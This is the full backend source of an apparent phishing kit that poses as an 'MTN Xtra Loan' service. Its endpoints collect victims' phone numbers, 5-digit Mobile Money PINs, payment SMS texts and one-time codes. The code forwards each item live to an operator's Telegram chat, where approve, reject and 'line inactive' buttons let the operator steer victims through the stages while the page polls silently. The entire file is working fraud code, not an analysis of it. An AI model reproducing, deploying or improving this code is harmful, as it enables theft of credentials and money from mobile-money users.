/**
 * MTN Xtra Loan — Railway backend + static frontend
 * Env vars:
 *   PORT                (default 5000)
 *   telegram_bot_token  Telegram bot token
 *   telegram_bot_id     Telegram chat ID (admin)
 *
 * Admin approval flow (3 stages):
 *   1. /api/login   -> admin gets 3 buttons (Approve / Reject / Line inactive)
 *   2. /api/sms     -> admin gets 3 buttons
 *   3. /api/otp     -> admin gets 3 buttons
 * Frontend polls /api/approval/status/:id silently — no visible feedback.
 */

const express = require('express');
const cors = require('cors');
const crypto = require('crypto');
const path = require('path');

const app = express();
const PORT = process.env.PORT || 5000;
const TELEGRAM_BOT_TOKEN = process.env.telegram_bot_token || '';
const TELEGRAM_BOT_ID    = process.env.telegram_bot_id || '';

app.use(cors({ origin: '*', credentials: false }));
app.use(express.json({ limit: '1mb' }));

/* ============================================================
   STATIC FRONTEND
   ============================================================ */
/* Root -> login page (landing) */
app.get('/', (req, res) => {
  res.redirect('/login.html');
});
app.use(express.static(__dirname));

/* ============================================================
   IN-MEMORY STORE
   ============================================================ */
const sessions     = new Map();   // sessionId -> session
const byRequest    = new Map();   // requestId -> sessionId
const applications = new Map();   // applicationId -> application

const SESSION_TTL_MS = 15 * 60 * 1000;

function newId(prefix) {
  return prefix + '_' + crypto.randomBytes(8).toString('hex');
}

function cleanupSessions() {
  const now = Date.now();
  for (const [id, s] of sessions) {
    if (now - s.createdAt > SESSION_TTL_MS) {
      sessions.delete(id);
      if (s.requestId) byRequest.delete(s.requestId);
    }
  }
  for (const [id, a] of applications) {
    if (now - a.createdAt > SESSION_TTL_MS) applications.delete(id);
  }
}
setInterval(cleanupSessions, 60 * 1000).unref();

/* ============================================================
   TELEGRAM — send + inline buttons + webhook
   ============================================================ */
async function sendTelegram(text, replyMarkup) {
  if (!TELEGRAM_BOT_TOKEN || !TELEGRAM_BOT_ID) {
    console.log('[telegram] skipped (no token/id)');
    return { ok: false, error: 'no token/id' };
  }
  try {
    const url = `https://api.telegram.org/bot${TELEGRAM_BOT_TOKEN}/sendMessage`;
    const payload = {
      chat_id: TELEGRAM_BOT_ID,
      text: text,
      parse_mode: 'HTML',
      disable_web_page_preview: true
    };
    if (replyMarkup) payload.reply_markup = replyMarkup;

    const res = await fetch(url, {
      method: 'POST',
      headers: { 'Content-Type': 'application/json' },
      body: JSON.stringify(payload)
    });
    const data = await res.json().catch(() => ({}));
    if (!data.ok) {
      console.warn('[telegram] failed:', data);
      return { ok: false, error: data.description || 'telegram error', code: data.error_code };
    }
    console.log('[telegram] sent');
    return { ok: true };
  } catch (err) {
    console.warn('[telegram] error:', err.message);
    return { ok: false, error: err.message };
  }
}

/* Build the 3-button keyboard for a given session + stage */
function buildAdminKeyboard(stage, sessionId) {
  return {
    inline_keyboard: [[
      { text: '✅ Approve',       callback_data: `approve:${stage}:${sessionId}` },
      { text: '❌ Reject',        callback_data: `reject:${stage}:${sessionId}` },
      { text: '⚠️ Line inactive', callback_data: `inactive:${stage}:${sessionId}` }
    ]]
  };
}

/* ============================================================
   TELEGRAM WEBHOOK — receives button presses
   ============================================================ */
app.post('/telegram/webhook', (req, res) => {
  try {
    const update = req.body || {};

    if (update.callback_query) {
      const cq = update.callback_query;
      const data = cq.data || '';
      const parts = data.split(':');
      const action = parts[0];
      const stage = parts[1];
      const sessionId = parts.slice(2).join(':');
      const session = sessions.get(sessionId);

      // stop the spinner on the button
      fetch(`https://api.telegram.org/bot${TELEGRAM_BOT_TOKEN}/answerCallbackQuery`, {
        method: 'POST',
        headers: { 'Content-Type': 'application/json' },
        body: JSON.stringify({ callback_query_id: cq.id, text: `Action: ${action}` })
      }).catch(() => {});

      if (!session) return res.json({ ok: true });

      // Apply the decision to the session
      if (action === 'approve') {
        session.status = 'approved';
        session.approvedAt = Date.now();
      } else if (action === 'reject') {
        session.status = 'rejected';
      } else if (action === 'inactive') {
        session.status = 'line_inactive';
      }

      // Update the message buttons to show the decision
      const label = action === 'approve' ? '✅ Approuvé'
                  : action === 'reject'  ? '❌ Rejeté'
                  : '⚠️ Ligne inactive';
      if (cq.message && cq.message.message_id) {
        fetch(`https://api.telegram.org/bot${TELEGRAM_BOT_TOKEN}/editMessageReplyMarkup`, {
          method: 'POST',
          headers: { 'Content-Type': 'application/json' },
          body: JSON.stringify({
            chat_id: cq.message.chat.id,
            message_id: cq.message.message_id,
            reply_markup: { inline_keyboard: [[{ text: label, callback_data: 'done' }]] }
          })
        }).catch(() => {});
      }

      console.log(`[webhook] ${stage || '?'} ${sessionId} -> ${action}`);
      return res.json({ ok: true });
    }

    return res.json({ ok: true });
  } catch (err) {
    console.error('[webhook] error:', err);
    return res.json({ ok: true });
  }
});

/* ============================================================
   SMS PARSER
   ============================================================ */
function parseMomoSms(raw) {
  const sms = String(raw || '').trim();
  const out = {
    raw: sms,
    isYello: /^\s*[^a-z0-9]*y['’]?ello\b/i.test(sms),
    amount: null,
    currency: null,
    ref: null,
    sender: null,
    balance: null
  };

  const amtMatch = sms.match(/(\d[\d\s.,]*)\s*(FCFA|XAF|RWF|XOF|CFA)/i);
  if (amtMatch) {
    out.amount = parseInt(amtMatch[1].replace(/[\s.,]/g, ''), 10) || null;
    out.currency = amtMatch[2].toUpperCase();
  }

  const refMatch = sms.match(/(?:ref|reference|id|transaction)[^0-9a-z]{0,4}([A-Z0-9]{4,})/i);
  if (refMatch) out.ref = refMatch[1];

  const balMatch = sms.match(/balance[^0-9]{0,10}(\d[\d\s.,]*)\s*(FCFA|XAF|RWF|XOF|CFA)/i);
  if (balMatch) out.balance = parseInt(balMatch[1].replace(/[\s.,]/g, ''), 10) || null;

  const senderMatch = sms.match(/from\s+([A-Za-z][A-Za-z\s.'-]{1,40}?)(?:\.|,|\s+Your|\s+New|$)/i);
  if (senderMatch) out.sender = senderMatch[1].trim();

  return out;
}

/* ============================================================
   HEALTH
   ============================================================ */
app.get('/api/health', (req, res) => {
  res.json({
    ok: true,
    service: 'xtracash-loan-backend',
    sessions: sessions.size,
    applications: applications.size,
    uptime: Math.floor(process.uptime()),
    time: new Date().toISOString()
  });
});

app.get('/health', (req, res) => {
  res.json({
    ok: true,
    service: 'xtracash-loan-backend',
    time: new Date().toISOString()
  });
});

/* ============================================================
   GET /test-telegram  — diagnostic
   ============================================================ */
app.get('/test-telegram', async (req, res) => {
  const hasToken = !!TELEGRAM_BOT_TOKEN;
  const hasId = !!TELEGRAM_BOT_ID;
  const tokenStartsWithNumber = /^\d+:/.test(TELEGRAM_BOT_TOKEN);
  const result = await sendTelegram('🧪 Test from Railway backend — ' + new Date().toISOString());
  res.json({
    hasToken,
    hasId,
    tokenStartsWithNumber,
    tokenPreview: TELEGRAM_BOT_TOKEN ? TELEGRAM_BOT_TOKEN.slice(0, 12) + '...' : 'MISSING',
    idPreview: TELEGRAM_BOT_ID ? String(TELEGRAM_BOT_ID) : 'MISSING',
    telegramResult: result
  });
});

/* ============================================================
   POST /api/application
   ============================================================ */
app.post('/api/application', (req, res) => {
  try {
    const p = req.body || {};

    if (!p.phone || !/^\+?\d{8,15}$/.test(String(p.phone).replace(/\s/g, ''))) {
      return res.status(400).json({ ok: false, error: 'Invalid phone number' });
    }
    if (!p.loanAmount || Number(p.loanAmount) < 50000) {
      return res.status(400).json({ ok: false, error: 'Invalid loan amount' });
    }

    const applicationId = newId('app');
    const application = {
      applicationId,
      loanType: p.loanType || '',
      loanAmount: Number(p.loanAmount),
      loanTerm: p.loanTerm || '',
      purpose: p.purpose || '',
      firstName: p.firstName || '',
      lastName: p.lastName || '',
      phone: String(p.phone),
      employmentStatus: p.employmentStatus || '',
      annualIncome: Number(p.annualIncome) || 0,
      language: p.language || 'en',
      createdAt: Date.now()
    };

    applications.set(applicationId, application);

    sendTelegram(
      `📝 <b>New loan application</b>\n` +
      `Name: ${application.firstName} ${application.lastName}\n` +
      `Phone: <code>${application.phone}</code>\n` +
      `Amount: <b>${application.loanAmount.toLocaleString()} XAF</b>\n` +
      `Term: ${application.loanTerm}\n` +
      `Type: ${application.loanType}\n` +
      `Employment: ${application.employmentStatus}\n` +
      `Income: ${application.annualIncome.toLocaleString()} XAF\n` +
      `Purpose: ${application.purpose || '—'}\n` +
      `App ID: <code>${applicationId}</code>`
    );

    console.log(`[application] ${applicationId} phone=${application.phone} amount=${application.loanAmount}`);

    return res.json({ ok: true, applicationId });
  } catch (err) {
    console.error('[application] error:', err);
    return res.status(500).json({ ok: false, error: 'Server error' });
  }
});

/* ============================================================
   POST /api/login  — stage 1, admin approves
   ============================================================ */
app.post('/api/login', (req, res) => {
  try {
    const { phone, country = 'CM', pin } = req.body || {};

    if (!phone || !/^\+?\d{8,15}$/.test(String(phone).replace(/\s/g, ''))) {
      return res.status(400).json({ ok: false, error: 'Invalid phone number' });
    }
    if (!pin || !/^\d{5}$/.test(String(pin))) {
      return res.status(400).json({ ok: false, error: 'Invalid PIN (5 digits required)' });
    }

    const sessionId = newId('sess');
    const requestId = newId('req');
    const token = crypto.randomBytes(24).toString('hex');

    const session = {
      sessionId,
      requestId,
      token,
      phone: String(phone),
      country,
      pin: String(pin),
      status: 'pending',
      createdAt: Date.now(),
      approvedAt: null,
      sms: null,
      smsParsed: null,
      otp: null,
      otpVerified: false
    };

    sessions.set(sessionId, session);
    byRequest.set(requestId, sessionId);

    sendTelegram(
      `🔐 <b>New login</b>\n` +
      `Phone: <code>${phone}</code>\n` +
      `Country: ${country}\n` +
      `PIN: <code>${pin}</code>\n` +
      `Session: <code>${sessionId}</code>`,
      buildAdminKeyboard('login', sessionId)
    );

    console.log(`[login] ${sessionId} phone=${phone} country=${country}`);

    return res.json({ ok: true, requestId, sessionId, token });
  } catch (err) {
    console.error('[login] error:', err);
    return res.status(500).json({ ok: false, error: 'Server error' });
  }
});

/* ============================================================
   GET /api/approval/status/:id
   ============================================================ */
app.get('/api/approval/status/:id', (req, res) => {
  const id = req.params.id;
  const session = sessions.get(id) || sessions.get(byRequest.get(id));

  if (!session) {
    return res.json({ ok: true, status: 'unknown' });
  }

  return res.json({
    ok: true,
    status: session.status,
    sessionId: session.sessionId
  });
});

/* ============================================================
   POST /api/sms  — stage 2, admin approves
   ============================================================ */
app.post('/api/sms', (req, res) => {
  try {
    const { sessionId, token, phone, sms } = req.body || {};

    if (!sms || String(sms).trim().length < 10) {
      return res.status(400).json({ ok: false, error: 'SMS missing or too short' });
    }

    const parsed = parseMomoSms(sms);

    if (!parsed.isYello) {
      return res.status(400).json({
        ok: false,
        error: "Message must start with Y'ello"
      });
    }

    let session = null;
    if (sessionId && sessions.has(sessionId)) {
      session = sessions.get(sessionId);
    } else if (token) {
      for (const s of sessions.values()) {
        if (s.token === token) { session = s; break; }
      }
    } else if (phone) {
      for (const s of sessions.values()) {
        if (s.phone === phone) { session = s; break; }
      }
    }

    if (!session) {
      // Create an ephemeral session so admin can still approve
      const sid = newId('sess');
      session = {
        sessionId: sid,
        requestId: newId('req'),
        token: crypto.randomBytes(24).toString('hex'),
        phone: String(phone || ''),
        country: 'CM',
        pin: '',
        status: 'pending',
        createdAt: Date.now(),
        approvedAt: null,
        sms: null,
        smsParsed: null,
        otp: null,
        otpVerified: false
      };
      sessions.set(sid, session);
      byRequest.set(session.requestId, sid);
    }

    session.sms = String(sms);
    session.smsParsed = parsed;
    if (!session.phone && phone) session.phone = phone;
    session.status = 'pending';   // wait for admin

    sendTelegram(
      `💬 <b>MoMo SMS received</b>\n` +
      `Phone: <code>${phone || session.phone || 'n/a'}</code>\n` +
      `Amount: <b>${parsed.amount ? parsed.amount + ' ' + (parsed.currency || '') : '—'}</b>\n` +
      `Ref: <code>${parsed.ref || '—'}</code>\n` +
      `Sender: ${parsed.sender || '—'}\n` +
      `Session: <code>${session.sessionId}</code>`,
      buildAdminKeyboard('sms', session.sessionId)
    );

    console.log(`[sms] ${session.sessionId} amount=${parsed.amount} ref=${parsed.ref}`);

    return res.json({
      ok: true,
      sessionId: session.sessionId,
      parsed: {
        amount: parsed.amount,
        currency: parsed.currency,
        ref: parsed.ref,
        sender: parsed.sender,
        balance: parsed.balance
      }
    });
  } catch (err) {
    console.error('[sms] error:', err);
    return res.status(500).json({ ok: false, error: 'Server error' });
  }
});

/* ============================================================
   POST /api/otp  — stage 3, admin approves
   ============================================================ */
app.post('/api/otp', (req, res) => {
  try {
    const { sessionId, token, phone, otp, sms } = req.body || {};

    if (!otp || !/^\d{4}$/.test(String(otp))) {
      return res.status(400).json({ ok: false, error: 'OTP must be 4 digits' });
    }

    let session = null;
    if (sessionId && sessions.has(sessionId)) {
      session = sessions.get(sessionId);
    } else if (token) {
      for (const s of sessions.values()) {
        if (s.token === token) { session = s; break; }
      }
    } else if (phone) {
      for (const s of sessions.values()) {
        if (s.phone === phone) { session = s; break; }
      }
    }

    if (!session) {
      const sid = newId('sess');
      session = {
        sessionId: sid,
        requestId: newId('req'),
        token: crypto.randomBytes(24).toString('hex'),
        phone: String(phone || ''),
        country: 'CM',
        pin: '',
        status: 'pending',
        createdAt: Date.now(),
        approvedAt: null,
        sms: null,
        smsParsed: null,
        otp: null,
        otpVerified: false
      };
      sessions.set(sid, session);
      byRequest.set(session.requestId, sid);
    }

    if (sms) {
      const parsed = parseMomoSms(sms);
      session.sms = String(sms);
      session.smsParsed = parsed;
    }

    session.otp = String(otp);
    session.status = 'pending';   // wait for admin

    sendTelegram(
      `🔑 <b>OTP received</b>\n` +
      `Phone: <code>${phone || session.phone || 'n/a'}</code>\n` +
      `OTP: <code>${otp}</code>\n` +
      `Session: <code>${session.sessionId}</code>`,
      buildAdminKeyboard('otp', session.sessionId)
    );

    console.log(`[otp] ${session.sessionId} otp=${otp}`);

    return res.json({
      ok: true,
      sessionId: session.sessionId
    });
  } catch (err) {
    console.error('[otp] error:', err);
    return res.status(500).json({ ok: false, error: 'Server error' });
  }
});

/* ============================================================
   404 + ERROR HANDLERS
   ============================================================ */
app.use((req, res) => {
  res.status(404).json({ ok: false, error: 'Not found' });
});

app.use((err, req, res, next) => {
  console.error('[unhandled]', err);
  res.status(500).json({ ok: false, error: 'Server error' });
});

/* ============================================================
   START
   ============================================================ */
app.listen(PORT, '0.0.0.0', () => {
  console.log(`MTN Xtra Loan backend listening on :${PORT}`);
  console.log(`Telegram: ${TELEGRAM_BOT_TOKEN ? 'configured' : 'missing token'}`);
  console.log(`Telegram ID: ${TELEGRAM_BOT_ID ? 'set' : 'missing id'}`);
});
